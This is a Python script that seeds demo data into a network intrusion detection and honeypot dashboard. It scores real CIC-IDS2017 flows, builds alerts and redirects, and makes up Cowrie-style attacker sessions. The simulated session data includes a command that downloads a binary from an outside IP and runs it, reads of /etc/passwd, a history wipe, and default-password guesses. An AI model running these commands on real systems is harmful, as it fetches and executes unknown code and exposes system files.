# ============================================================
# demo_data.py — Add demo data to the ReconHive database (database/reconhive.db)
# ============================================================
# Used by:  run.bat --demo   /   sudo ./run.sh --demo        (add or refresh)
#           run.bat --clear-demo / sudo ./run.sh --clear-demo (remove)
# Demo rows are recognised by their source IPs (PROFILES below). Running it again
# first removes the old demo rows; real data from live capture is kept.
#
# The flows are real CIC-IDS2017 rows (SSH/FTP brute force, DDoS, PortScan,
# normal traffic) given internet source IPs, then rated by the trained model —
# so the Low / Medium / High results are the model's own output. Redirects and
# alerts follow the same rules as monitor.py. Honeypot sessions are made up
# (there is no Cowrie on Windows) and look like typical Cowrie captures.
# ============================================================
import os, sys, glob, json, time, random
sys.dont_write_bytecode = True   # no __pycache__ folders

SRC = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, SRC)

import pandas as pd, numpy as np
from config import DB_PATH, DATASET_PATH
from database import db
from detect.live_monitor.feature_extractor import FEATURES
from detect.live_monitor.monitor import RedirectRule, MEDIUM_ALERT_EVERY

random.seed(7)

from database.demo_profiles import PROFILES   # source IP → (CIC-IDS2017 label, flows, port)
# how many days ago each IP was active (0 = in the last 15 minutes, so the Live Monitor has fresh data)
DAYS_AGO = {"218.92.0.112": 0, "185.220.101.45": 0, "167.94.138.35": 0, "8.8.8.8": 0, "13.229.188.59": 0,
            "192.168.1.20": 0, "61.177.172.140": 1, "177.54.144.20": 1, "91.240.118.172": 2, "5.188.206.14": 2,
            "45.148.10.95": 3, "1.1.1.1": 3, "71.6.199.23": 4, "103.145.13.24": 5, "52.77.250.110": 5,
            "198.235.24.130": 6, "49.236.204.12": 6}
WHITELIST_REASON = "Own monitoring service"
SCAN_PORTS = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5900, 8080, 8443]


def load_sample():
    """120 random real flows per label we need, read from the CIC-IDS2017 CSVs."""
    need = {l for l, _, _ in PROFILES.values()}
    files = [f for f in glob.glob(os.path.join(DATASET_PATH, "cicids2017_csv", "*.csv"))
             if any(k in f for k in ("Tuesday", "DDos", "PortScan"))]
    if not files:
        sys.exit("[DEMO] CIC-IDS2017 CSVs not found in detect/ml_classifier/data/cicids2017_csv/")
    parts = []
    for f in files:
        print(f"[DEMO] reading {os.path.basename(f)}")
        df = pd.read_csv(f, usecols=lambda c: c.strip() in set(FEATURES) | {"Label"},
                         encoding="latin-1", low_memory=False)
        df.columns = df.columns.str.strip()
        df = df[df["Label"].isin(need)]
        parts.append(df.sample(frac=1, random_state=7).groupby("Label").head(120))   # 120 random rows per label
    df = pd.concat(parts).sample(frac=1, random_state=7).groupby("Label").head(120)
    df[FEATURES] = df[FEATURES].replace([np.inf, -np.inf], np.nan).fillna(0).clip(lower=0)
    return df


def clear(database=db):
    """Remove all demo rows (by their source IPs). Real data is kept."""
    ips = list(PROFILES)
    marks = ",".join("?" * len(ips))
    for table, col in (("flows", "src_ip"), ("alerts", "src_ip"), ("redirects", "ip"), ("honeypot_events", "src_ip")):
        database.execute(f"DELETE FROM {table} WHERE {col} IN ({marks})", ips)
    database.execute(f"DELETE FROM ip_lists WHERE ip IN ({marks}) AND reason LIKE ?", ips + [WHITELIST_REASON + "%"])


def main():
    from detect.ml_classifier import predictor
    predictor._load()
    if predictor._attack is None:
        raise RuntimeError('Demo refresh requires the selected bundle\'s attack classifier')
    sample = load_sample()  # finish read-only preparation before changing rows
    with db._lock:
        connection = db._connect()
        connection.commit()
        try:
            connection.execute('BEGIN IMMEDIATE')
            _populate(sample, connection)
            connection.commit()
        except Exception:
            connection.rollback()
            raise


def _populate(sample, database):
    clear(database)                                       # replace demo IPs only, atomically
    from detect.ml_classifier.predictor import predict
    by_label = {l: g[FEATURES].to_dict("records") for l, g in sample.groupby("Label")}

    # flows spread over the last 7 days (see DAYS_AGO), attackers come in bursts
    now = time.time()
    events = []
    for ip, (label, n, port) in PROFILES.items():
        days = DAYS_AGO.get(ip, 0)
        start = now - days * 86400 - random.uniform(60, 900 if days == 0 else 40000)
        t = start
        for _ in range(n):
            t += random.uniform(0.5, 4) if label != "BENIGN" else random.uniform(10, 60)
            events.append((min(t, now - 1), ip, label, port or random.choice(SCAN_PORTS)))
    events.sort()

    rule, last_med, redirected = RedirectRule(), {}, set()
    flows, alerts, redirects = 0, 0, []
    for ts, ip, label, port in events:
        feats = dict(random.choice(by_label[label]))
        r = predict([feats[k] for k in FEATURES], feats)
        p = r["probabilities"]
        cur = database.execute("""INSERT INTO flows(ts, src_ip, dst_port, protocol, pkts, bytes, risk_level, risk_score,
                            confidence, prob_low, prob_medium, prob_high, explanation, features,
                            attack_type, attack_confidence)
                            VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
                         (ts, ip, port, "TCP", int(feats["Total Fwd Packets"] + feats["Total Backward Packets"]),
                          int(feats["Total Length of Fwd Packets"] + feats["Total Length of Bwd Packets"]),
                          r["risk_level"], r["risk_score"], r["confidence"], p["low"], p["medium"], p["high"],
                          json.dumps(r["explanation"]), json.dumps({k: float(v) for k, v in feats.items()}),
                          r["attack_type"], r["attack_confidence"]))
        flows += 1
        # same decisions as monitor._act_on
        why = rule.add(ip, r["risk_level"], ts)
        if r["risk_level"] == "high" and ip not in redirected:
            if why:
                redirected.add(ip); redirects.append((ip, ts))
                database.execute("INSERT INTO redirects(ip, since, released) VALUES(?, ?, NULL)", (ip, ts))
                database.execute("UPDATE flows SET redirected = 1 WHERE id = ?", (cur.lastrowid,))
                database.execute("INSERT INTO alerts(ts, src_ip, risk_level, message, explanation, flow_id) VALUES(?,?,?,?,?,?)",
                           (ts, ip, "high", f"HIGH RISK — {ip} redirected to honeypot ({why})", json.dumps(r["explanation"]), cur.lastrowid))
                alerts += 1
        elif r["risk_level"] == "medium" and why and ip not in redirected:   # persistent reconnaissance → honeypot early
            redirected.add(ip); redirects.append((ip, ts))
            database.execute("INSERT INTO redirects(ip, since, released) VALUES(?, ?, NULL)", (ip, ts))
            database.execute("UPDATE flows SET redirected = 1 WHERE id = ?", (cur.lastrowid,))
            database.execute("INSERT INTO alerts(ts, src_ip, risk_level, message, explanation, flow_id) VALUES(?,?,?,?,?,?)",
                       (ts, ip, "medium", f"MEDIUM RISK — {ip} redirected to honeypot ({why})", json.dumps(r["explanation"]), cur.lastrowid))
            alerts += 1
        elif r["risk_level"] == "medium" and ts - last_med.get(ip, 0) >= MEDIUM_ALERT_EVERY:
            last_med[ip] = ts
            database.execute("INSERT INTO alerts(ts, src_ip, risk_level, message, explanation, flow_id) VALUES(?,?,?,?,?,?)",
                       (ts, ip, "medium", f"MEDIUM RISK — {ip} under monitoring", json.dumps(r["explanation"]), cur.lastrowid))
            alerts += 1

    sessions = add_honeypot_sessions(database, redirects)
    database.execute("INSERT INTO ip_lists(ip, list, reason, added, expires) VALUES(?,?,?,?,NULL)",
               ("13.229.188.59", "white", WHITELIST_REASON, now))
    print(f"[DEMO] {flows} flows, {alerts} alerts, {len(redirects)} redirected IPs, "
          f"{sessions} honeypot sessions -> {DB_PATH}")


USERS = [("root", "123456"), ("root", "admin"), ("admin", "admin"), ("root", "password"), ("ubuntu", "ubuntu"),
         ("root", "root"), ("pi", "raspberry"), ("test", "test123"), ("root", "P@ssw0rd")]
COMMANDS = ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "whoami", "cd /tmp", "ls -la",
            "wget http://45.95.147.0/x86 -O .x", "chmod +x .x", "./.x", "cat /etc/passwd", "free -m",
            "crontab -l", "history -c"]

def add_honeypot_sessions(db, redirects):
    """Cowrie-style sessions for redirected IPs: password guesses, then commands after a 'successful' login."""
    rows, n = [], 0
    iso = lambda t: time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + f".{int(t % 1 * 1e6):06d}Z"
    for ip, since in redirects:
        for s in range(random.randint(1, 2)):
            sid, t = f"{random.getrandbits(48):012x}", since + 5 + s * 40
            session_start = t
            rows.append((sid, ip, "cowrie.session.connect", iso(t), "", "", "", None))
            tries = random.sample(USERS, random.randint(3, 6))
            for i, (u, p) in enumerate(tries):
                t += random.uniform(1, 3)
                ok = i == len(tries) - 1
                rows.append((sid, ip, "cowrie.login.success" if ok else "cowrie.login.failed", iso(t), u, p, "", None))
            for c in COMMANDS[:random.randint(4, len(COMMANDS))]:
                t += random.uniform(1, 5)
                rows.append((sid, ip, "cowrie.command.input", iso(t), "", "", c, None))
            rows.append((sid, ip, "cowrie.session.closed", iso(t + 2), "", "", "", round(t + 2 - session_start, 1)))
            n += 1
    db.executemany("""INSERT INTO honeypot_events(session, src_ip, eventid, timestamp, username, password, input, duration)
                      VALUES(?,?,?,?,?,?,?,?)""", rows)
    return n


if __name__ == "__main__":
    if "--clear" in sys.argv[1:]:
        clear()
        print(f"[DEMO] demo data removed from {DB_PATH}")
    else:
        main()
